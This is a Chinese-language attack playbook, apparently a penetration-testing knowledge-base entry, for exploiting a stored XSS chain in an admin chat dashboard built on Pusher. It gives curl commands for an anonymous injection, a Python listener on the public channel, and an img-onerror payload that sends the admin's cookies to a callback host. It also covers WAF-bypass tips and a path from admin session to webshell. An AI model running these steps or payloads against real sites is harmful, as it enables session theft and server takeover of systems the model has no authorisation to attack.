# /admin-chat/ 匿名写入 → Pusher 公开频道零转义 → 管理看板 innerHTML 存储型 XSS

## 结论（三段式链路，缺一不成立）
1. **写入口无鉴权**：`POST /admin-chat/send.php` 接受 JSON，匿名可写，无 Cookie/CSRF token/nonce/Referer 校验，成功返回 `200` + `{}`。
2. **分发不转义**：服务端把 `user` 字段原样经 Pusher **public channel** `admin-channel` 广播（public channel 本身也零鉴权，见 KB `pusher-public-channel-anon-subscribe-realtime-leak`）。
3. **渲染 sink 不转义**：`/admin-chat/index.php` 用字符串拼接把 `payload.user` 插入 `innerHTML`，只有 `message` 走了 `escapeHtml`。

→ 任何打开 `/admin-chat/` 的浏览器（通常是管理员）收到 `new-message` 即同源执行注入 HTML/JS。消息在频道上实时广播、反复回放给新订阅者，按存储型 XSS 计。

前置条件：`/admin-chat/` 公开可访问 + Pusher 用 public channel。**不需要任何账号、凭据、nonce。**

## 步骤 1：确认看板公开、抓 Pusher 配置
```bash
curl -sk --noproxy '*' -m 25 https://<TARGET>/admin-chat/ -o pg.html -w '%{http_code} %{size_download}\n'
# 期望 200（本目标 3721B），页面含：
#   <title>Admin Chat Dashboard</title>
#   window.pusherConfig = { key:'<PUSHER_KEY>', cluster:'<CLUSTER>', ... }
#   new Pusher(key,{cluster}).subscribe('admin-channel')
#   channel.bind('new-message', appendMessage)
grep -oE "subscribe\('[^']*'\)|key:\s*'[^']*'|cluster:\s*'[^']*'" pg.html
curl -s https://<TARGET>/admin-chat/README.md   # 自述：public channel 'admin-channel' and no auth
```

## 步骤 2：确认 sink 不转义 user
```bash
curl -sk --noproxy '*' https://<TARGET>/admin-chat/index.php -o ac.html -w '%{http_code}\n'
grep -o "innerHTML[^;]*" ac.html
```
期望看到：
```js
node.innerHTML = '<div class="meta"><strong>' + (payload.user||'User') + '</strong> — ' + time + '</div>' +
                 '<div class="text">' + (payload.message ? escapeHtml(payload.message) : '') + '</div>';
```
判据：**只有 `message` 调用了 `escapeHtml`，`user` 直接拼进 `innerHTML`**。

## 步骤 3：匿名注入
```bash
curl -s -m 20 -X POST https://<TARGET>/admin-chat/send.php \
  -H 'Content-Type: application/json' \
  --data '{"user":"<img src=x onerror=window.__xss=1>MARK","message":"probe"}'
# → HTTP 200
# → {}
```
无 Cookie、无 Origin/Referer、无 CSRF/nonce 也成功 ⇒ 未授权写入成立。

## 步骤 4：证明广播零转义（旁听验证，可选但推荐）
匿名订阅公开频道即可看到自己刚投递的内容：
```python
import asyncio, json, websockets
async def main():
    url = "wss://ws-<CLUSTER>.pusher.com/app/<PUSHER_KEY>?protocol=7&client=js&version=8.0.0"
    async with websockets.connect(url, max_size=2**23) as ws:
        await ws.send(json.dumps({"event":"pusher:subscribe","data":{"channel":"admin-channel"}}))
        while True:
            m = json.loads(await ws.recv())
            if m.get("event") == "new-message":
                print("EVT:", json.dumps(m, ensure_ascii=False)); break
asyncio.run(main())
```
期望：
```json
{"event":"new-message","data":"{\"user\":\"<img src=x onerror=window.__xss=1>MARK\",\"message\":\"probe\",\"time\":1794104019}","channel":"admin-channel"}
```
`user` 保持原始尖括号。**对照**：同频道里经 WordPress visitor 消息接口写入的 `user` 是 `&lt;img ...`（已实体化）——说明整站把转义责任放在客户端，而客户端只对 `message` 做了，`user` 漏掉。

## 判据汇总
- **成立**：`send.php` 匿名 200 + 广播中 `user` 原样 + `index.php` 对 `user` 无 `escapeHtml`（拼接进 `innerHTML`）。
- **证伪**：`send.php` 要鉴权（401/403/nonce 缺失）；广播里 `user` 已 HTML 实体化；`index.php` 对 `user` 也调了 `escapeHtml`/`textContent`。

## 影响链（为什么 high）
打开 `/admin-chat/` 的通常是管理员本人。脚本同源执行后可：
1. 读取同源会话/Cookie、代管理员发起后台请求（主题编辑器 / 插件上传 / 选项写入）；
2. 借后台写 PHP 文件 → webshell；
3. 或直接把看板里的聊天/余额/PIN 等敏感数据外带（参见 Pusher 旁听条目）。

外带型 payload 示例（避免 alert 暴露）：
```html
<img src=x onerror="new Image().src='//<CALLBACK>/?c='+encodeURIComponent(document.cookie)">
```

## 失败常见原因
1. **send.php 4xx/被 WAF 拦**：换 `Content-Type: application/x-www-form-urlencoded`；仍被拦则 `--noproxy '*' --resolve <domain>:443:<origin_ip>` 直连源站。
2. **200 但旁听收不到**：`key`/`cluster`/频道名已轮换 → 回步骤 1 现取；或 `send.php` 实际是 WordPress `admin-ajax.php` 入口（插件版，`action=visitor_chat_send` + nonce），那是另一条链路（KB 1030 同插件家族）。
3. **看板有 CSP**：`<img onerror>` 属行内事件处理器，同样受 `script-src` 限制；需确认无 CSP 或存在允许的 gadget。
4. **注入后迟迟没触发**：XSS 只在有人（管理员）打开看板时才执行，看板不常开。先用步骤 4 证明广播可达，再评估危害面，不要因为没收到回连就判否。
5. **只能注入 message**：说明该目标只对 `user` 做了过滤而 `message` 是转义位——本目标的转义方向相反，注意别照抄字段。

## 边界
- `message` 字段已 `escapeHtml`，不能注入；唯一可控 sink 是 `user`。
- 广播为实时事件，本目标未发现历史消息落库（无清理接口需求，但也意味着只在触发窗口内有害）。
- `/admin-chat/` 与 WordPress「Admin Chat」插件的 `admin-ajax.php` 系列 handler 是**两套不同实现**，别混用请求格式。
